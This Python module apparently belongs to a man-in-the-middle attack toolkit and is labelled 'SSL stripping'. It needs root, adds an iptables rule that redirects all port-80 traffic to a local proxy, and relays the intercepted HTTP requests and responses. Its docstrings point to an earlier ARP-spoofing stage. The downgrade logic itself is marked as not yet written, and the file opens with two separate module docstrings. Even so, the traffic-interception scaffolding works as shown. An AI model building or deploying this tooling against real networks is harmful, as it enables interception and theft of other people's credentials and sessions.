"""SSL stripping"""

"""Traffic capture"""

from __future__ import annotations

import http.client
import subprocess
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

from .utils.net import require_root

LISTEN_PORT = 8080


class _StripHandler(BaseHTTPRequestHandler):
    """For now: a transparent pass-through proxy."""

    def do_GET(self):
        self._proxy("GET")

    def log_message(self, *args):
        pass  # silence default request logging

    def _proxy(self, method: str) -> None:
        host = self.headers.get("Host")
        if not host:
            self.send_error(400)
            return
        headers = {k: v for k, v in self.headers.items()
                   if k.lower() not in ("accept-encoding", "connection")}
        conn = http.client.HTTPConnection(host, timeout=10)
        conn.request(method, self.path, headers=headers)
        resp = conn.getresponse()
        raw = resp.read()

        self.send_response(resp.status)
        for k, v in resp.getheaders():
            if k.lower() in ("content-length", "transfer-encoding", "connection"):
                continue
            self.send_header(k, v)
        self.send_header("Content-Length", str(len(raw)))
        self.end_headers()
        self.wfile.write(raw)


class SSLStripper:
    """Lifecycle wrapper, same start/stop shape as the ARP stage."""

    def __init__(self, listen_port: int = LISTEN_PORT) -> None:
        self.listen_port = listen_port
        self._server: ThreadingHTTPServer | None = None

    def _redirect_rule(self, action: str) -> None:
        # "-A" adds the rule, "-D" removes it
        subprocess.run(
            ["iptables", "-t", "nat", action, "PREROUTING", "-p", "tcp",
             "--dport", "80", "-j", "REDIRECT", "--to-port", str(self.listen_port)],
            check=True,
        )

    def start(self) -> None:
        require_root()
        self._redirect_rule("-A")
        self._server = ThreadingHTTPServer(("", self.listen_port), _StripHandler)
        threading.Thread(target=self._server.serve_forever, daemon=True).start()

    def stop(self) -> None:
        if self._server:
            self._server.shutdown()
        try:
            self._redirect_rule("-D")
        except subprocess.CalledProcessError:
            pass